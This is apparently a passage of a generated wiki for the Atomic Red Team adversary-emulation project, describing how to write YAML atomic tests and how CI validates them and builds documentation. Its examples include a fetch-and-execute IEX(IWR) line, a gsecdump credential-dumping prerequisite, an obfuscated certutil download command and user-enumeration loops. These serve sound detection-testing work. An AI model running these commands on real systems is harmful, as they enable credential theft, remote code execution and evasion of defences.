    name: powershell  # Or cmd, sh, bash, manual, etc.
    elevation_required: false  # true if admin/root is required
```

Sources:
- atomics/T1027/T1027.yaml
- atomics/T1033/T1033.yaml

### Step 4: Define the Core Components

#### Name and Description

The name should be concise but descriptive, and the description should explain what the test does, what it demonstrates, and what happens upon successful execution.

Example:
```yaml
name: Decode base64 Data into Script
description: |
  Creates a base64-encoded data file and decodes it into an executable shell script

  Upon successful execution, sh will execute art.sh, which is a base64 encoded command, 
  that echoes `Hello from the Atomic Red Team` and uname -v
```

#### Supported Platforms

List all platforms where your test can run:
```yaml
supported_platforms:
- windows
- macos
- linux
```

For cloud-specific tests, you can use `aws`, `azure`, `gcp`, or `container`.

#### Input Arguments

Define the parameters that can be customized:
```yaml
input_arguments:
  output_file:
    description: File to output results to
    type: string
    default: %temp%\T1083Test1.txt
```

Valid input types include: `string`, `path`, `url`, `integer`, or `boolean`.

#### Dependencies

Specify any prerequisites for the test:
```yaml
dependency_executor_name: powershell  # Executor for dependency checks
dependencies:
- description: Gsecdump must exist on disk at specified location (#{gsecdump_exe})
  prereq_command: |
    if (Test-Path "#{gsecdump_exe}") {exit 0} else {exit 1}
  get_prereq_command: |
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    $parentpath = Split-Path "#{gsecdump_exe}"; $binpath = "$parentpath\gsecdump-v2b5.exe"
    IEX(IWR "https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/Public/Invoke-WebRequestVerifyHash.ps1" -UseBasicParsing)
    if(Invoke-WebRequestVerifyHash "#{gsecdump_url}" "$binpath" #{gsecdump_bin_hash}){
      Move-Item $binpath "#{gsecdump_exe}"
    }
```

The `prereq_command` should return exit code 0 if the prerequisite is satisfied, or 1 if not. The `get_prereq_command` should install or set up the prerequisite.

#### Executor

Define how to execute the test:
```yaml
executor:
  command: |
    dir /s c:\ >> #{output_file}
    dir "%userprofile%\Desktop\*.*" >> #{output_file}
  cleanup_command: |
    del #{output_file}
  name: command_prompt
  elevation_required: false
```

Common executor types:
- `command_prompt` (Windows cmd.exe)
- `powershell` (Windows PowerShell)
- `sh` (Unix shell)
- `bash` (Bash shell)
- `manual` (Manual execution steps)

If your test requires administrator/root privileges, set `elevation_required: true`.

Sources:
- atomics/T1083/T1083.md
- atomics/T1003/T1003.md

## Special Executor Types

### Manual Execution

For tests that cannot be fully automated, use the `manual` executor:

```yaml
executor:
  steps: |
    1. Copy the following command into the command prompt after replacing #{remote_file} 
       and #{local_path} with your desired URL and filename.

       certutil —ૹu૰rlࢰca࣢c෯he  –‮spli؅t‮‭ −"൏ᶠ൸" #{remote_file} #{local_path}

    2. Press enter to execute the command. You will find the file or webpage you specified 
       saved to the file you specified in the command.
  name: manual
```

The manual executor provides step-by-step instructions for users to follow rather than executing commands automatically.

Sources:
- atomics/T1027/T1027.md (Atomic Test #8)

## Testing and Validation

Before submitting your atomic test, you should:

1. Test it on the supported platforms to ensure it works as expected
2. Verify that the cleanup command properly restores the system state
3. Check if your test follows the required format

```mermaid
flowchart TB
    A["Create Atomic Test"] --> B["Test Locally"]
    B --> C{"Works as expected?"}
    C -- No --> D["Fix Issues"]
    D --> B
    C -- Yes --> E["Create Pull Request"]
    E --> F["Automated Validation"]
    F --> G{"Passes Validation?"}
    G -- No --> D
    G -- Yes --> H["Test Merged"]
    
    style A stroke-width:2px
    style H stroke-width:2px
```

Sources:
- .github/workflows/validate-atomics.yml
- .github/workflows/generate-docs.yml

## GUID Generation

Each atomic test needs a unique GUID. You can leave the `auto_generated_guid` field empty or add a placeholder, and it will be automatically generated during the pull request process:

```yaml
auto_generated_guid: 
```

The GitHub Actions workflow will automatically generate a GUID if one isn't provided.

Sources:
- atomic_red_team/guid.py
- .github/workflows/generate-docs.yml

## Documentation Generation

Markdown documentation is automatically generated from the YAML files. You don't need to manually create or update the `.md` files in the technique directories.

The GitHub Actions workflow in `.github/workflows/generate-docs.yml` handles this process whenever changes are merged to the master branch.

Sources:
- .github/workflows/generate-docs.yml
- atomic_red_team/atomic_doc_template.md.erb

## Best Practices

### Keep Tests Focused

Each atomic test should focus on demonstrating a specific aspect of a technique. Don't try to cover multiple techniques in a single test.

### Use Meaningful Variable Names

Input argument names should be descriptive and clearly indicate their purpose:

```yaml
input_arguments:
  remote_host:  # Good: Clear what this is for
    description: Remote hostname or IP address
    type: string
    default: localhost
```

### Provide Comprehensive Dependencies

Ensure your test includes all necessary dependencies and clear instructions for obtaining them:

```yaml
dependencies:
  - description: PsExec tool from Sysinternals must exist in the ExternalPayloads directory
    prereq_command: |
      if (Test-Path "PathToAtomicsFolder\..\ExternalPayloads\PsExec.exe") { exit 0} else { exit 1}
    get_prereq_command: |
      New-Item -Type Directory "PathToAtomicsFolder\..\ExternalPayloads\" -ErrorAction Ignore -Force | Out-Null
      Invoke-WebRequest "https://download.sysinternals.com/files/PSTools.zip" -OutFile "PathToAtomicsFolder\..\ExternalPayloads\PsTools.zip"
      Expand-Archive "PathToAtomicsFolder\..\ExternalPayloads\PsTools.zip" "PathToAtomicsFolder\..\ExternalPayloads\PsTools" -Force
      Copy-Item "PathToAtomicsFolder\..\ExternalPayloads\PsTools\PsExec.exe" "PathToAtomicsFolder\..\ExternalPayloads\PsExec.exe" -Force
```

### Always Include Cleanup Commands

Ensure your tests clean up after themselves:

```yaml
cleanup_command: |
  taskkill /f /im calculator.exe >nul 2>nul
  Remove-Item $env:temp\T1027js.zip -ErrorAction Ignore
```

### Handle Errors Gracefully

Use error handling in your commands to prevent failures if files don't exist or conditions aren't met:

```yaml
cleanup_command: |
  Remove-Item -Path #{output_file} -ErrorAction Ignore
```

Sources:
- atomics/T1569.002/T1569.002.yaml
- atomics/T1027/T1027.yaml

## Real-World Example

Here's a complete example of a simple atomic test:

```yaml
- name: System Owner/User Discovery
  auto_generated_guid: 4c4959bf-addf-4b4a-be86-8d09cc1857aa
  description: |
    Identify System owner or users on an endpoint.

    Upon successful execution, cmd.exe will spawn multiple commands against a target host to identify usernames. Output will be via stdout. 
    Additionally, two files will be written to disk - computers.txt and usernames.txt.
  supported_platforms:
  - windows
  input_arguments:
    computer_name:
      description: Name of remote computer
      type: string
      default: localhost
  executor:
    command: |
      cmd.exe /C whoami
      wmic useraccount get /ALL
      quser /SERVER:"#{computer_name}"
      quser
      qwinsta.exe /server:#{computer_name}
      qwinsta.exe
      for /F "tokens=1,2" %i in ('qwinsta /server:#{computer_name} ^| findstr "Active Disc"') do @echo %i | find /v "#" | find /v "console" || echo %j > computers.txt
      @FOR /F %n in (computers.txt) DO @FOR /F "tokens=1,2" %i in ('qwinsta /server:%n ^| findstr "Active Disc"') do @echo %i | find /v "#" | find /v "console" || echo %j > usernames.txt
    name: command_prompt
```

Sources:
- atomics/T1033/T1033.yaml

## Conclusion

Creating effective atomic tests is crucial for the success of the Atomic Red Team project. By following the format and guidelines described in this document, you can contribute valuable tests that help security teams validate their defenses against real-world attack techniques.

For information about the test validation process and documentation generation, see [Test Validation and Documentation](#7.2).

---

# Page: Test Validation and Documentation

# Test Validation and Documentation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/assign-labels.yml](.github/workflows/assign-labels.yml)
- [.github/workflows/generate-docs.yml](.github/workflows/generate-docs.yml)
- [.github/workflows/validate-atomics.yml](.github/workflows/validate-atomics.yml)
- [Gemfile](Gemfile)
- [atomic-red-team.gemspec](atomic-red-team.gemspec)
- [atomic_red_team/guid.py](atomic_red_team/guid.py)
- [atomics/T1020/T1020.yaml](atomics/T1020/T1020.yaml)
- [atomics/T1033/T1033.yaml](atomics/T1033/T1033.yaml)
- [poetry.lock](poetry.lock)
- [pyproject.toml](pyproject.toml)

</details>



This page covers the processes for validating atomic tests and generating documentation for the Atomic Red Team framework. It explains how tests are verified for compliance with the required format, how they are assigned unique identifiers, and how documentation is automatically generated. For information about creating new atomic tests, see [Creating New Atomic Tests](#7.1).

## Overview

The test validation and documentation system ensures that all atomic tests in the repository maintain consistent quality, follow a standardized format, and are properly documented. This is crucial for the usability and reliability of the Atomic Red Team framework.

```mermaid
flowchart TD
    subgraph "Test Validation and Documentation Process"
        A["New/Modified Atomic Test"] --> B["Format Validation"]
        B --> C["GUID Generation"]
        C --> D["Documentation Generation"]
        D --> E["Multiple Output Formats"]
        
        E --> F["Markdown Docs"]
        E --> G["CSV Indexes"]
        E --> H["ATT&CK Navigator Layers"]
        E --> I["Matrix Documentation"]
    end
```

Sources: [.github/workflows/validate-atomics.yml](), [.github/workflows/generate-docs.yml]()

## Validation Process

Atomic tests must conform to a specific YAML structure to be accepted into the repository. The validation process checks each test against this specification.

### Validation Workflow

When a pull request is submitted, GitHub Actions automatically triggers the validation workflow to ensure test quality and consistency.

```mermaid
flowchart LR
    subgraph "Validation Pipeline"
        A["Pull Request"] --> B["Checkout Repository"]
        B --> C["Setup Python Environment"]
        C --> D["Install Dependencies"]
        D --> E["Run Validation Script"]
        E --> F["Generate Labels"]
        F --> G["Upload Results"]
    end
    
    subgraph "Label Assignment"
        G --> H["Download Artifact"]
        H --> I["Unzip Artifact"]
        I --> J["Assign Labels"]
        J --> K["Assign Reviewers"]
    end
```

Sources: [.github/workflows/validate-atomics.yml](), [.github/workflows/assign-labels.yml]()

### Validation Criteria

The validation process checks for:

1. Correct YAML syntax
2. Required fields (attack_technique, display_name, atomic_tests)
3. Proper structure for each atomic test
4. Valid input arguments and executors
5. Platform compatibility

## GUID Management

Each atomic test must have a unique identifier (GUID) to enable tracking, referencing, and managing tests across the framework.

### GUID Generation Process

GUIDs are automatically generated for tests that don't already have one, ensuring uniqueness across all tests in the repository.

```mermaid
flowchart TD
    A["Parse YAML File"] --> B{"Has GUID?"}
    B -->|Yes| C["Verify GUID Uniqueness"]
    B -->|No| D["Generate New GUID"]
    D --> E["Check Against Used GUIDs"]
    E -->|Unique| F["Add GUID to Test"]
    E -->|Not Unique| D
    F --> G["Update Used GUIDs File"]
    C -->|Unique| H["Keep Existing GUID"]
    C -->|Not Unique| D
```

Sources: [atomic_red_team/guid.py]()

The GUID generation system:
- Uses UUID4 to create random GUIDs
- Checks against previously used GUIDs to ensure uniqueness
- Updates the used_guids.txt file to track all assigned GUIDs

## Documentation Generation

Documentation is automatically generated from the atomic test YAML files to ensure consistency between the tests and their documentation.

### Documentation Generation Workflow

```mermaid
flowchart LR
    A["YAML Test Files"] --> B["Ruby Documentation Generator"]
    B --> C["GUID Generator"]
    C --> D["Generate Counter"]
    D --> E["Documentation Outputs"]
    
    E --> F["Markdown Files"]
    E --> G["CSV Index Files"]
    E --> H["ATT&CK Navigator Layers"]
    E --> I["Matrix Documentation"]
```

Sources: [.github/workflows/generate-docs.yml]()

### Documentation Formats

The documentation system generates several output formats:

| Format | Purpose | Location |
|--------|---------|----------|
| Markdown | Human-readable documentation | atomics/[technique-id]/*.md |
| CSV | Machine-readable index | index.csv, windows-index.csv, etc. |
| ATT&CK Navigator Layers | Visualization in ATT&CK Navigator | art-navigator-layer.json, etc. |
| Matrix Documentation | Technique matrix by tactic | matrix.md, windows-matrix.md, etc. |

## GitHub Workflow Automation

The validation and documentation processes are fully automated through GitHub Actions workflows.

### Automated Workflow on Pull Requests

When a pull request is submitted:

1. The `validate-atomics` workflow runs to validate the test format
2. Labels are generated based on the modified techniques
3. The `assign-labels` workflow assigns labels and reviewers to the PR

### Automated Workflow on Merge to Master

When changes are merged to the master branch:

1. The `generate-docs` workflow runs to update documentation
2. GUIDs are generated for any new tests
3. Documentation is generated in all formats
4. Changes are committed back to the repository

```mermaid
flowchart TD
    subgraph "PR Workflow"
        A["Submit PR"] --> B["Validate Atomics"]
        B --> C["Generate Labels"]
        C --> D["Assign Labels & Reviewers"]
        D --> E["PR Review"]
        E --> F["Merge PR"]
    end
    
    subgraph "Post-Merge Workflow"
        F --> G["Generate GUIDs"]
        G --> H["Update Counter"]
        H --> I["Generate Documentation"]
        I --> J["Commit Changes"]
    end
```

Sources: [.github/workflows/validate-atomics.yml](), [.github/workflows/assign-labels.yml](), [.github/workflows/generate-docs.yml]()

## Test Format Validation

The validation process checks that each atomic test follows the required YAML structure:

### Required Structure for Atomic Tests

```
attack_technique: T1033
display_name: System Owner/User Discovery
atomic_tests:
- name: System Owner/User Discovery
  auto_generated_guid: 4c4959bf-addf-4b4a-be86-8d09cc1857aa
  description: |
    Identify System owner or users on an endpoint.
  supported_platforms:
  - windows
  input_arguments:
    computer_name:
      description: Name of remote computer
      type: string
      default: localhost
  executor:
    command: |
      cmd.exe /C whoami
    name: command_prompt
```

Sources: [atomics/T1033/T1033.yaml](), [atomics/T1020/T1020.yaml]()

Each test must include:
- A unique auto-generated GUID
- A clear description of what the test does
- Supported platforms
- Input arguments (if needed)
- An executor with a defined command

## Example Validation and Documentation Flow

Here's an example of the full process from test creation to documentation:

1. A contributor creates or modifies an atomic test YAML file
2. They submit a pull request
3. The validation workflow runs and verifies the test format
4. If validation fails, the contributor is notified to fix issues
5. The PR is labeled with relevant techniques and assigned to reviewers
6. After review and approval, the PR is merged
7. The documentation workflow generates GUIDs if needed
8. Documentation is generated in all formats
9. Changes are committed back to the repository

This automated process ensures consistent quality and documentation across all atomic tests in the repository.